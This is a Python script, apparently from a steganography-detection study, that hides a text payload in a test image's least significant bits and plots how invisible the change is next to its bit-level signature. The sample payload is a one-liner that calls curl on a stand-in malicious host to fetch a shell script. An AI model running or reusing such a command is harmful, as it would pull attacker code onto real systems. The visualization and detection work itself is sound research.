import os
import torch
import numpy as np
import matplotlib.pyplot as plt
from dados.dataset import carregar_dados
from esteganografia.atacante import AtacanteLSB


def extrair_plano_lsb(tensor_img: torch.Tensor) -> np.ndarray:
    """Extrai o bit menos significativo (LSB) e transforma em imagem visualizável (0 ou 1)."""
    img_uint8 = torch.round(tensor_img * 255).to(torch.uint8)
    lsb = (img_uint8 & 1).float()  # (3, 32, 32) com valores 0.0 ou 1.0
    # Média entre os 3 canais RGB para visualizar a densidade de bits alterados
    return lsb.mean(dim=0).numpy()


def gerar_grafico_desafio_visual():
    os.makedirs("resultados/graficos", exist_ok=True)
    _, _, teste = carregar_dados()
    atacante = AtacanteLSB()

    imagens_teste, _ = next(iter(teste))
    img_limpa = imagens_teste[0]  # Primeira imagem do lote de teste (3, 32, 32)

    # Payload de código inédito para injetar na imagem
    payload = (
        "import os, subprocess; "
        "subprocess.run(['curl', '-s', 'http://malicious.site/payload.sh'], check=True); "
        "# Exfiltracao simulada via LSB em canal oculto"
    )
    img_infectada = atacante.esconder(img_limpa, payload)

    # Cálculo da diferença absoluta ampliada (1/255 vira 1.0 branco puro)
    diff_ampliada = torch.abs(img_infectada - img_limpa) * 255.0
    diff_visual = torch.clamp(diff_ampliada.max(dim=0).values, 0.0, 1.0).numpy()

    # Extração dos planos LSB antes e depois
    lsb_limpa = extrair_plano_lsb(img_limpa)
    lsb_infectada = extrair_plano_lsb(img_infectada)

    # MSE entre original e infectada
    mse_ataque = torch.mean((img_infectada - img_limpa) ** 2).item()

    # --- Plotagem (1 linha x 5 colunas) ---
    fig, axes = plt.subplots(1, 5, figsize=(16, 3.8), dpi=300)
    plt.subplots_adjust(wspace=0.18, top=0.78, bottom=0.08)

    # 1. Imagem Limpa
    axes[0].imshow(img_limpa.permute(1, 2, 0).numpy(), interpolation="nearest")
    axes[0].set_title("1. Imagem Original\n(Classe: LIMPA)", fontsize=10, fontweight="bold")
    axes[0].axis("off")

    # 2. Imagem Infectada
    axes[1].imshow(img_infectada.permute(1, 2, 0).numpy(), interpolation="nearest")
    axes[1].set_title(f"2. Com Payload Oculto\n(MSE: {mse_ataque:.6f})", fontsize=10, fontweight="bold")
    axes[1].axis("off")

    # 3. Pixels Alterados (Diferença Ampliada 255x)
    axes[2].imshow(diff_visual, cmap="inferno", vmin=0, vmax=1, interpolation="nearest")
    axes[2].set_title("3. Pixels Modificados\n(Diferença × 255)", fontsize=10, fontweight="bold", color="#b22222")
    axes[2].axis("off")

    # 4. Plano LSB Original
    axes[3].imshow(lsb_limpa, cmap="gray", vmin=0, vmax=1, interpolation="nearest")
    axes[3].set_title("4. Plano LSB Limpo\n(Ruído Natural)", fontsize=10, fontweight="bold")
    axes[3].axis("off")

    # 5. Plano LSB Infectado
    axes[4].imshow(lsb_infectada, cmap="gray", vmin=0, vmax=1, interpolation="nearest")
    axes[4].set_title("5. Plano LSB Infectado\n(Assinatura do Código)", fontsize=10, fontweight="bold", color="#0055aa")
    axes[4].axis("off")

    fig.suptitle(
        "Invisibilidade Visual vs. Assinatura Matemática da Esteganografia LSB",
        fontsize=13,
        fontweight="bold",
        y=0.95,
    )

    caminho_saida = "resultados/graficos/01_desafio_visual_lsb.png"
    plt.savefig(caminho_saida, dpi=300, bbox_inches="tight", facecolor="white")
    plt.close()
    print(f"✅ Gráfico salvo com sucesso em: {caminho_saida}")


if __name__ == "__main__":
    gerar_grafico_desafio_visual()